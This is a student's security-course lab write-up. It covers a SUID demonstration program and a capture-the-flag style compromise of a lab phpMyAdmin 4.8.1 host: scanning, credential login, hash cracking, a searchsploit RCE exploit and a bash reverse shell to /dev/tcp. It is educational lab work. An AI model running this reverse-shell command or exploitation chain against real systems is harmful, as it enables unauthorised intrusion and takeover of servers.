# Class Activity 10.1 - Linux Permission Vulnerabilities

Create the script below:
```c
#include <stdlib.h>
#include <pwd.h>
#include <stdio.h>
#include <unistd.h>

/*
SEC335 Illustrate SUID Programs
* based on: https://stackoverflow.com/questions/8953424/how-to-get-the-username-in-c-c-in-linux
* Make sure run the following
* sudo chown root:root nameofprogram
* sudo chmod u+s nameofprogram
*/

int main(int argc, char *argv[])
{
    struct passwd *pw;
    uid_t uid;

    uid = geteuid();
    pw = getpwuid(uid);
    if (pw)
    {
        puts(pw->pw_name);
        exit(EXIT_SUCCESS);
    }
    else
    {
        puts("Error");
        exit(EXIT_FAILURE);
    }
}
```

After you create the script run this command: `sudo gcc effective_user.c -o effective_user`

Now whenever you run the script you should see your user:
```
./effective_user
champuser

sudo ./effective_user
root
```

If **effective_user** file is owned by root, change it so champuser owns the file.  
`sudo chown champuser:champuser effetive_user`

If you are looking for your program you can run the following:
```
find / -perm -4000 -type f 2>/dev/null
```


SSH into 10.0.17.200 with your cyber.local user and password: `ssh ____.____@cyber.local@10.0.17.200`




## Deliverables

### Deliverable 1
<img width="auto" height="auto" alt="image" src="https://github.com/user-attachments/assets/c82fa637-f3ed-4996-afaa-fe596d2cc23f" />

### Deliverable 2
<img width="auto" height="auto" alt="image" src="https://github.com/user-attachments/assets/347bb412-3058-4d0d-a61a-d02e294d5dda" />

<img width="auto" height="auto" alt="image" src="https://github.com/user-attachments/assets/af060797-77a4-470c-b31c-537c99699133" />

### Deliverable 3
<img width="auto" height="auto" alt="image" src="https://github.com/user-attachments/assets/07f61a88-b13f-4374-98d8-045ef6ade4cb" />

### Deliverable 4
<img width="auto" height="auto" alt="image" src="https://github.com/user-attachments/assets/00bc0b1c-4cc0-4115-9896-bdcacd68f0aa" />

### Deliverable 5
<img width="auto" height="auto" alt="image" src="https://github.com/user-attachments/assets/3927b680-b7b2-4361-be92-deb1074c2135" />

### Deliverable 6
<img width="auto" height="auto" alt="image" src="https://github.com/user-attachments/assets/bb31590a-f8a3-486a-8b94-e6d41488ebd6" />

<img width="auto" height="auto" alt="image" src="https://github.com/user-attachments/assets/ea69f44f-0593-43c3-9d81-037e8b3dbec7" />

### Deliverable 7
<img width="auto" height="auto" alt="image" src="https://github.com/user-attachments/assets/540f9aae-e9cb-4d24-976c-f0ba352ae0c5" />


# Lab 10.2 - Exploiting Nancurinir

## Target
nancurinir.shire.org

## Target IP
10.0.5.28  
I found this from a previous lab

<img width="auto" height="auto" alt="image" src="https://github.com/user-attachments/assets/76614525-4699-42b1-a7e8-2720c1907c4a" />

## Open Ports
<img width="auto" height="auto" alt="image" src="https://github.com/user-attachments/assets/ce51f4de-539f-426b-b140-2caded3d1c41" />

80/tcp http

`nmap -sV 10.0.5.28`

## Discovered Vulnerabilities
I ran a directory buster on the target and found a directory under phpmyadmin.

<img width="auto" height="auto" alt="image" src="https://github.com/user-attachments/assets/7995f886-7726-4101-802a-e3ec64184b08" />

After navigating to the page I was given a login with a username and password.

<img width="auto" height="auto" alt="image" src="https://github.com/user-attachments/assets/574de8ab-a0e4-49e7-8042-e83a9464dd62" />

## Achieving a foothold
Ok logging in was super easy  
**Username:** gandalf  
**Password:** shallnotpass

<img width="auto" height="auto" alt="image" src="https://github.com/user-attachments/assets/5ba0ec24-5169-4c75-9011-77a2d60158d6" />

## Granting Root Access
I extracted the database information and found the SHA of the root password

<img width="auto" height="auto" alt="image" src="https://github.com/user-attachments/assets/b4976f5d-5318-4408-9427-8b4c0759ee9f" />

Now using [crackstation](https://crackstation.net) I cracked the hash and found the password was `gandalfthewhite`

Now we have to figure out how to use this username and password...

Finding the verison of phpMyAdmin we know its on 4.8.1

<img width="auto" height="auto" alt="image" src="https://github.com/user-attachments/assets/ca77cddf-6f1c-4d78-a283-39bc0df5920d" />

After using `searchsploit` we can find known vulnerabilities with that version:

<img width="auto" height="auto" alt="image" src="https://github.com/user-attachments/assets/40f24ef1-3009-49c6-aebd-76eba855816d" />


The one we will be looking at the is Remote Code Execution `php/webapps/50457.py`

Then searchsploit using file name:

<img width="auto" height="auto" alt="image" src="https://github.com/user-attachments/assets/9c0c7bea-7b78-49c5-88e5-35c139280724" />

Now we know the file path and can copy it to our directory to start!

Ok so i started a netcat listener for port 4444

<img width="auto" height="auto" alt="{DF868A46-8692-4EB9-8F3A-CF6624C9F0C0}" src="https://github.com/user-attachments/assets/2083c5d9-2824-4799-b172-5154decf16c2" />

Then I ran this command to activate our backdoor: `python3 50457.py 10.0.5.28 80 /phpmyadmin gandalf shallnotpass "bash -c 'exec bash -i &>/dev/tcp/10.0.17.29/4444 <&1'"`

<img width="auto" height="auto" alt="{BCFA2A54-868F-413E-83B9-67175AA1CFBE}" src="https://github.com/user-attachments/assets/8d1f04a5-b0cd-41b0-8d24-70cd2ebef3a3" />

Back to the netcat listener we now have access, but not entirely.

- Issue with the shell not displaying
`python3 -c 'import pty; pty.spawn("/bin/bash")'`
This should fix

## User Flag
```
cd /
ls
cat user-flag.txt
```
<img width="auto" height="auto" alt="image" src="https://github.com/user-attachments/assets/cce0c6dc-31f5-4224-9333-1c79610feb65" />


## Root Flag
Switch users to gandalf with `su gandalf` then type the password we had found earlier cracking the hash: **gandalfthewhite**
```
cd ~
ls
cat root-flag.txt
```
<img width="auto" height="auto" alt="image" src="https://github.com/user-attachments/assets/9fe4e5b3-cdf7-485e-a91c-783c3de954b4" />


## Reflection
This was a very lengthy lab, it took a lot of trial and error. Thankfull Furkan helped with the shell with bash otherwise I would not know how. My original idea did not work at all with trying to use the week 7 simple-backdoor php script to implement on the system.